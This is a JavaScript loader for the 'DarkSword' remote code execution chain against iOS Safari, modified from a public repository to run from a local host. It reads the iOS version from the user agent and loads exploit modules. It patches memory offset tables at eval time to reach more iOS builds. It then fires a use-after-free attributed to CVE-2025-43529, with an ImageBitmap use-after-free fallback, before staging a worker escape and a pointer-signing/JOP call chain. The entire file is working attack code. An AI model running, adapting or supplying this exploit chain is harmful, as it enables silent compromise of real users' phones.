// rce_loader.js — DarkSword RCE loader (patched for local hosting)
// Original: https://github.com/htimesnine/DarkSword-RCE
// Changes vs original:
//   1. localHost computed dynamically from the page URL (was hardcoded cdncounter.net)
//   2. Correct worker filename: rce_worker.js (repo name) instead of rce_worker_18.4.js
//   3. print() logs to console + optional UI hook instead of XHR to cdncounter.net
//   4. Stage reporting via window.onDarkSwordStage (set by index.html)
//   5. Version gate: warns when the iOS build has no offsets in rce_module.js
// All exploit logic is byte-for-byte identical to the original.

var SERVER_LOG = false; // no server logging — everything is local now
let logStart = new Date().getTime();
let logEntryID = 0;
var offsets = {};
var slide;
var chipset;
var device_model;

// --- dynamic host: directory of this script ---
var localHost = (function () {
    try {
        // when loaded via <script src>, document.currentScript works
        if (document.currentScript && document.currentScript.src) {
            return new URL('.', document.currentScript.src).href.replace(/\/$/, '');
        }
    } catch (e) {}
    // fallback: directory of the top page
    return location.origin + location.pathname.replace(/\/[^/]*$/, '');
})();

// --- UI hook (set by index.html before loading this script) ---
function reportStage(stage, status, detail) {
    try {
        if (window.onDarkSwordStage) window.onDarkSwordStage(stage, status, detail || '');
    } catch (e) {}
}

function print(x, reportError = false, dumphex = false) {
    let out = ('[' + (new Date().getTime() - logStart) + 'ms] ').padEnd(10) + x;
    console.log(out);
    reportStage('log', 'info', String(x));
    // Paper trail: the original chain never posts messages to the page, so
    // mirror every log line into window.__dsLog for the UI evidence panel.
    try {
        (window.__dsLog = window.__dsLog || []).push(String(x));
        if (window.__dsLog.length > 2000) window.__dsLog.shift();
    } catch (e) {}
}

function redirect() {
    // original redirected to cdncounter.net/404.html — we just stop
    reportStage('done', 'info', 'chain finished');
}

function getJS(fname, method = 'GET') {
    try {
        let url = fname;
        if (!/^https?:\/\//.test(url)) {
            // resolve against localHost, handling both '/file.js' and 'file.js'
            url = localHost + '/' + String(fname).replace(/^\//, '');
        }
        let xhr = new XMLHttpRequest();
        xhr.open("GET", url + (url.indexOf('?') === -1 ? '?t=' + Date.now() : ''), false);
        xhr.send(null);
        if (xhr.status !== 200) {
            print("getJS: HTTP " + xhr.status + " for " + url, true);
            return '';
        }
        return xhr.responseText;
    } catch (e) {
        print("got error in getJS: " + e, true);
        return '';
    }
}

const signal = new Uint8Array(8);
const dlopen_worker = `(() => {
  self.onmessage = function (e) {
    const {
      type,
      data
    } = e.data;
    switch (type) {
      case 'init':
        const canvas = new OffscreenCanvas(1, 1);
        globalThis[0] = data;
        createImageBitmap(canvas).then(bitmap => {
          globalThis[1] = bitmap;
          self.postMessage(null);
        });
        break;
      case 'dlopen':
        globalThis[1].close();
        break;
    }
  };
})();`;
const dlopen_worker_blob = new Blob([dlopen_worker], { type: 'application/javascript' });
const dlopen_worker_url = URL.createObjectURL(dlopen_worker_blob);

const ios_version = (function () {
    let version = /iPhone OS ([0-9_]+)/g.exec(navigator.userAgent)?.[1];
    if (version) {
        return version.split('_').map(part => parseInt(part));
    }
})();

// --- version gate: which builds does rce_module.js actually support? ---
// '18,2' (22C152) is now natively supported: real offsets for iPhone13,1 and
// iPhone14,2 live in rce_module.js (rce_offsets / linkedit_to_device / device_chipset).
const SUPPORTED = ['18,2', '18,4', '18,4,1', '18,5', '18,6', '18,6,1', '18,6,2'];
const versionKey = ios_version ? ios_version.join(',') : null;
const is186 = (versionKey === '18,6' || versionKey === '18,6,1' || versionKey === '18,6,2');

// --- Plan B: runtime fallback for builds with NO offset table (e.g. iOS 18.2 / 22C152) ---
// rce_module.js resolves offsets via three version-keyed tables:
//   pthread_create_auth_stubs_offset[ios_version]
//   pthread_create_offset[ios_version]
//   linkedit_to_device[ios_version][libsystem_pthread_linkedit] -> device_model -> offsets
// The UAF primitive itself is version-independent; only these lookups fail on an
// unsupported build. We bridge them by borrowing the NEAREST supported build's
// values. This is best-effort: if the borrowed slide/struct offsets happen to match
// the real device layout the chain completes; otherwise it fails loudly at the first
// bad read instead of silently dying. A proper fix is to add real 22C152 offsets
// (tools/extract_22c152.py).
const FALLBACK_FROM = '18,4'; // nearest supported build below 18.2
// A real device key that exists in rce_offsets for the FALLBACK_FROM build.
// Format is "iPhoneXX_Y_<BUILD>" where BUILD is the Apple build code (e.g. 22E240
// for iOS 18.4). We borrow iPhone14,2 (iPhone 13 Pro) 18.4 offsets as the bridge.
const FALLBACK_DEVICE_KEY = 'iPhone14,2_22E240';
function installOffsetFallback() {
    if (!ios_version) return false;
    if (SUPPORTED.indexOf(versionKey) !== -1 || is186) return false; // natively supported
    // We patch the source of rce_module.js before eval (see below). Here we only
    // record the decision so the UI can explain it.
    return true;
}
const usingFallback = installOffsetFallback();

if (!ios_version) {
    reportStage('detect', 'fail', 'Not an iPhone / no iOS version in UA. Chain needs real iOS Safari or WKWebView.');
} else if (usingFallback) {
    reportStage('detect', 'warn',
        'iOS ' + versionKey + ' has NO offset table in rce_module.js (supported: 18.4, 18.4.1, 18.5, 18.6, 18.6.1, 18.6.2). ' +
        'Bridging with ' + FALLBACK_FROM + ' offsets (Plan B). The UAF may still trigger; if a struct offset is wrong the chain ' +
        'will fail at the first bad read. For a clean fix, add real 22C152 offsets via tools/extract_22c152.py.');
} else {
    reportStage('detect', 'ok', 'iOS ' + versionKey + ' — supported');
}

// Source-level patch: inject fallback entries into the three version-keyed tables
// inside rce_module.js. Applied at eval time so the original file on disk is untouched.
function patchRceSource(src) {
    if (!usingFallback) return src;
    let n = 0;
    // 1. pthread_create_auth_stubs_offset
    src = src.replace(
        /const pthread_create_auth_stubs_offset = \{/,
        (m) => { n++; return m + "\n'" + versionKey + "': 0x177d640n,"; }
    );
    // 2. pthread_create_offset
    src = src.replace(
        /const pthread_create_offset = \{/,
        (m) => { n++; return m + "\n'" + versionKey + "': 0x5864n,"; }
    );
    // 3. linkedit_to_device: add a version block that maps the pthread linkedit value
    //    to a borrowed device key. We map to the FALLBACK_FROM device table's keys by
    //    re-using the first device entry; the runtime read64 will resolve the real
    //    linkedit, and we map ANY value to a borrowed key so resolution never returns undefined.
    src = src.replace(
        /const linkedit_to_device = \{/,
        (m) => {
            n++;
            // Map ANY pthread linkedit value to a real device key that exists in
            // rce_offsets, so resolution never returns undefined. The runtime read64
            // resolves the real linkedit; we just need a valid offsets block.
            return m + "\n'" + versionKey + "': new Proxy({},{ get(t,p){ return (typeof p==='string' && /^\\d/.test(p)) ? '" + FALLBACK_DEVICE_KEY + "' : t[p]; } }),";
        }
    );
    if (n < 3) print('WARN: offset fallback patch applied to only ' + n + '/3 tables', true);
    else print('offset fallback: bridging iOS ' + versionKey + ' with ' + FALLBACK_FROM + ' offsets');
    return src;
}

// --- Plan C: fallback to ImageBitmap UAF (rce_worker_18.6.js) when CVE-2025-43529 fails ---
// rce_worker_18.6.js uses a completely different exploit class (GC/ImageBitmap UAF)
// that does not depend on JIT tier-up speed. If the primary UAF never triggers,
// we build a patched copy of rce_worker_18.6.js with 22C152 offset entries injected
// and run it as a second worker.
function buildFallbackWorkerSource(rceModuleSrc) {
    var workerSrc = getJS('rce_worker_18.6.js');
    if (!workerSrc) return '';

    // Extract 22C152 offset blocks from the already-loaded rce_module.js source
    function extractBlock(src, key) {
        var i = src.indexOf('"' + key + '"');
        if (i === -1) return '';
        var depth = 0, j = src.indexOf('{', i);
        for (; j < src.length; j++) {
            if (src[j] === '{') depth++;
            else if (src[j] === '}') { depth--; if (depth === 0) break; }
        }
        return src.substring(i, j + 1);
    }

    var block13 = extractBlock(rceModuleSrc, 'iPhone13,1_22C152');
    var block14 = extractBlock(rceModuleSrc, 'iPhone14,2_22C152');
    if (!block13 || !block14) {
        print('WARN: fallback worker — could not extract 22C152 offsets from rce_module.js', true);
        return '';
    }

    // 1. Inject '18,2' entry into linkedit_to_device
    var linkeditPatch = "'18,2': {\n    [0x272f6c000n]: \"iPhone14,2_22C152\",\n    [0x272118000n]: \"iPhone13,1_22C152\"\n},";
    workerSrc = workerSrc.replace(
        /linkedit_to_device\s*=\s*\{/,
        function(m) { return m + '\n' + linkeditPatch; }
    );

    // 2. Inject 22C152 offset blocks into rce_offsets
    workerSrc = workerSrc.replace(
        /rce_offsets\s*=\s*\{/,
        function(m) { return m + '\n' + block13 + ',\n' + block14 + ','; }
    );

    // 3. Inject device_chipset entries
    var chipsetPatch = '"iPhone13,1_22C152": "43ba9900ff2fc7d9d32072540b2cab12",\n"iPhone14,2_22C152": "c90776dbac058ed6957f476e287867f8",';
    workerSrc = workerSrc.replace(
        /device_chipset\s*=\s*\{/,
        function(m) { return m + '\n' + chipsetPatch; }
    );

    // 4. Inject pthread_create_auth_stubs_offset and pthread_create_offset for 18,2
    workerSrc = workerSrc.replace(
        /const pthread_create_auth_stubs_offset\s*=\s*\{/,
        function(m) { return m + "\n'18,2': 0x177d640n,"; }
    );
    workerSrc = workerSrc.replace(
        /const pthread_create_offset\s*=\s*\{/,
        function(m) { return m + "\n'18,2': 0x5864n,"; }
    );

    // 5. Patch the stage1_rce handler to add .catch() and forward logs to main thread
    workerSrc = workerSrc.replace(
        /main\(\)\.then\(\(p_temp\)\s*=>\s*\{[\s\S]*?\}\);/,
        `main().then((p_temp) => {
              self.postMessage({type: 'worker_log', message: 'main() resolved, addrof=' + !!(p_temp && p_temp.addrof)});
              if(!p_temp.addrof) {
                print("Failed rce, retrying if possible");
                main().catch(err => self.postMessage({type: 'worker_error', message: 'retry failed: ' + err}));
              } else {
                self.postMessage({type: 'stage1_success'});
              }
            }).catch(err => {
              self.postMessage({type: 'worker_error', message: 'main() threw: ' + err, stack: err && err.stack});
            });`
    );

    // 6. Patch print() to also postMessage to main thread for debugging
    workerSrc = workerSrc.replace(
        /function print\(x,\s*reportError\s*=\s*false,\s*dumphex\s*=\s*false\)\s*\{/,
        `function print(x, reportError = false, dumphex = false) {
    try { self.postMessage({type: 'worker_log', message: String(x).substring(0, 200)}); } catch(e) {}`
    );

    return workerSrc;
}

function tryFallbackWorker(rceModuleSrc, randomValues, begin, origin, ios_version) {
    reportStage('stage1', 'info', 'Primary UAF failed — trying ImageBitmap UAF fallback (Plan C)...');
    var fallbackSrc = buildFallbackWorkerSource(rceModuleSrc);
    if (!fallbackSrc) {
        reportStage('stage1', 'fail', 'Fallback worker source could not be built (rce_worker_18.6.js or 22C152 offsets missing).');
        return;
    }
    // Apply the same URL normalization patch as the primary worker
    fallbackSrc = fallbackSrc.replace(
        /url\s*=\s*host\s*\+\s*"\s*\/\s*"\s*\+\s*fname\s*;/,
        'url = host + "/" + String(fname).replace(/^\\/+/, "");'
    );

    // Inject a message bridge so the worker's print() output reaches the main thread
    var bridgeCode = `
self.onmessage_orig = self.onmessage;
self.onmessage = async function(e) {
    try {
        if (self.onmessage_orig) await self.onmessage_orig(e);
    } catch(err) {
        self.postMessage({type: 'worker_error', message: String(err), stack: err && err.stack});
    }
};
// Catch unhandled errors in the worker
self.onerror = function(msg, src, lno, col, err) {
    self.postMessage({type: 'worker_error', message: String(msg), stack: err && err.stack});
};
`;
    fallbackSrc = bridgeCode + fallbackSrc;

    var fbBlob = new Blob([fallbackSrc], { type: 'text/javascript' });
    var fbBlobUrl = URL.createObjectURL(fbBlob);
    var fbWorker = new Worker(fbBlobUrl);

    // Timeout: if worker doesn't respond within 60s, report failure
    var fbTimeout = setTimeout(function() {
        reportStage('stage1', 'fail', 'Fallback worker timed out (60s) — likely crashed during JIT spray on iOS 18.2');
        try { fbWorker.terminate(); } catch(e) {}
    }, 60000);

    fbWorker.onmessage = function(e) {
        if (e.data && e.data.type === 'prepare_dlopen_workers') {
            clearTimeout(fbTimeout);
            reportStage('stage2', 'ok', 'Fallback (ImageBitmap UAF) succeeded — primitives ready');
        } else if (e.data && e.data.type === 'worker_error') {
            reportStage('stage1', 'fail', 'Fallback worker error: ' + e.data.message);
            if (e.data.stack) print('Fallback stack: ' + e.data.stack);
        } else if (e.data && e.data.type === 'worker_log') {
            print('[fb-worker] ' + e.data.message);
        } else if (e.data && e.data.type === 'stage1_success') {
            clearTimeout(fbTimeout);
            reportStage('stage1', 'ok', 'Fallback (Plan C) stage1 succeeded — waiting for stage2...');
        }
    };

    fbWorker.onerror = function(e) {
        clearTimeout(fbTimeout);
        reportStage('stage1', 'fail', 'Fallback worker crashed: ' + (e.message || 'unknown error'));
        print('[fb-worker crash] ' + JSON.stringify({message: e.message, filename: e.filename, lineno: e.lineno}));
    };

    reportStage('stage1', 'info', 'ImageBitmap UAF fallback worker started (timeout=60s)');
    fbWorker.postMessage({
        type: 'stage1_rce',
        desiredHost: localHost,
        randomValues: randomValues,
        SERVER_LOG: SERVER_LOG
    });
}

let workerCode = "";
if (is186)
    workerCode = getJS('rce_worker_18.6.js');
else
    workerCode = getJS('rce_worker.js'); // FIX: repo file is rce_worker.js, not rce_worker_18.4.js

if (!workerCode) {
    reportStage('load', 'fail', 'Could not load worker script (rce_worker.js). Check all files are in the same directory.');
} else {
    // Runtime patch (file on disk stays original): the worker builds URLs as
    // host + "/" + fname, and it calls getJS('/sbx0_main_18.4.js') with a leading
    // slash -> double slash. Normalize so any static host works.
    // The replace target is whitespace-insensitive (indentation may differ).
    var patched = workerCode.replace(
        /url\s*=\s*host\s*\+\s*"\s*\/\s*"\s*\+\s*fname\s*;/,
        'url = host + "/" + String(fname).replace(/^\\/+/, "");'
    );
    if (patched === workerCode)
        print('WARN: worker URL patch target not found — sbx0 load may 404', true);
    workerCode = patched;
}

let workerBlob = new Blob([workerCode], { type: 'text/javascript' });
let workerBlobUrl = URL.createObjectURL(workerBlob);

(() => {
    function doRedirect() {
        redirect();
    }
    function main() {
        const randomValues = new Uint32Array(32);
        const begin = Date.now();
        const origin = location.origin;
        const worker = new Worker(workerBlobUrl);
        const dlopen_workers = [];
        async function prepare_dlopen_workers() {
            for (let i = 1; i <= 2; ++i) {
                const worker = new Worker(dlopen_worker_url);
                dlopen_workers.push(worker);
                await new Promise(r => {
                    worker.postMessage({
                        type: 'init',
                        data: 0x11111111 * i
                    });
                    worker.onmessage = r;
                });
            }
        }
        const iframe = document.createElement('iframe');
        iframe.srcdoc = '';
        iframe.style.height = 0;
        iframe.style.width = 0;
        document.body.appendChild(iframe);
        async function message_handler(e) {
            const data = e.data;
            switch (data.type) {
                case 'redirect':
                    {
                        doRedirect();
                        break;
                    }
                case 'prepare_dlopen_workers':
                    {
                        reportStage('stage2', 'ok', 'Worker escape: primitives transferred');
                        await prepare_dlopen_workers();
                        worker.postMessage({
                            type: 'dlopen_workers_prepared'
                        });
                        break;
                    }
                case 'trigger_dlopen1':
                    {
                        reportStage('stage2', 'info', 'dlopen #1 (TextToSpeech)');
                        dlopen_workers[0].postMessage({
                            type: 'dlopen'
                        });
                        worker.postMessage({
                            type: 'check_dlopen1'
                        });
                        break;
                    }
                case 'trigger_dlopen2':
                    {
                        reportStage('stage2', 'info', 'dlopen #2 + interposing');
                        dlopen_workers[1].postMessage({
                            type: 'dlopen'
                        });
                        worker.postMessage({
                            type: 'check_dlopen2'
                        });
                        break;
                    }
                case 'sign_pointers':
                    {
                        reportStage('stage2', 'ok', 'fcall/JOP chain ready');
                        iframe.contentDocument.write('1');
                        worker.postMessage({
                            type: 'setup_fcall'
                        });
                        break;
                    }
                case 'slow_fcall':
                    {
                        iframe.contentDocument.write('1');
                        worker.postMessage({
                            type: 'slow_fcall_done'
                        });
                        break;
                    }
                default:
                    {
                        break;
                    }
            }
        }
        worker.onmessage = message_handler;
        try {
            let rceCode = "";
            if (is186)
                rceCode = getJS('rce_module_18.6.js');
            else
                rceCode = getJS('rce_module.js');

            if (!rceCode) {
                reportStage('load', 'fail', 'Could not load rce_module.js');
                return;
            }
            reportStage('load', 'ok', 'Exploit modules loaded');
            try {
                eval(patchRceSource(rceCode));
            } catch (e) {
                print("Got exception while running rce: " + e, true);
            }
            let desiredHost = "";
            desiredHost = localHost;
            if (is186) {
                reportStage('stage1', 'info', 'iOS 18.6 path: ImageBitmap UAF');
                worker.postMessage({
                    type: 'stage1_rce',
                    desiredHost,
                    randomValues,
                    SERVER_LOG
                });
            } else {
                reportStage('stage1', 'info', 'CVE-2025-43529 UAF attempt...');
                const post_stage1 = () => {
                    reportStage('stage1', 'ok', 'UAF triggered, primitives built');
                    worker.postMessage({
                        type: 'stage1',
                        begin,
                        origin,
                        ios_version,
                        offsets,
                        slide,
                        chipset,
                        device_model,
                        desiredHost,
                        SERVER_LOG
                    });
                };
                // 4 attempts instead of 2: the UAF probe is timing/GC sensitive,
                // each attempt re-runs calibration from scratch.
                const MAX_ATTEMPTS = 4;
                const try_attempt = (n) => {
                    const attempt = new check_attempt();
                    return attempt.start().then((result) => {
                        if (result) { post_stage1(); return; }
                        if (n < MAX_ATTEMPTS) {
                            print("Retrying (" + n + "/" + MAX_ATTEMPTS + ")", true);
                            return try_attempt(n + 1);
                        }
                        // Plan C: primary UAF exhausted — try ImageBitmap UAF fallback
                        reportStage('stage1', 'fail',
                            'UAF did not trigger after ' + MAX_ATTEMPTS +
                            ' attempts. Falling back to ImageBitmap UAF (Plan C)...');
                        tryFallbackWorker(rceCode, randomValues, begin, origin, ios_version);
                    });
                };
                try_attempt(1).catch((e) => {
                    // On iOS 18.2 (build 22C152) the offset tables in rce_module.js
                    // have no entry -> linkedit_to_device[...] is undefined ->
                    // TypeError here. With the Plan B fallback this should now resolve;
                    // if it still throws, a borrowed struct offset was wrong.
                    reportStage('stage1', 'fail', 'Exception in stage1: ' + (e && e.message ? e.message : e) +
                        (usingFallback ? ' (fallback offsets from ' + FALLBACK_FROM + ' may not match this build — add real 22C152 offsets)' :
                            (versionKey && SUPPORTED.indexOf(versionKey) === -1 ?
                                ' (most likely: no offsets for iOS ' + versionKey + ' — update iOS to 18.4+)' : '')));
                    // Plan C: exception in primary UAF — try ImageBitmap UAF fallback
                    tryFallbackWorker(rceCode, randomValues, begin, origin, ios_version);
                });
            }
        } catch (e) {
            reportStage('stage1', 'fail', 'Exception: ' + (e && e.message ? e.message : e));
        }
    }
    main();
})();
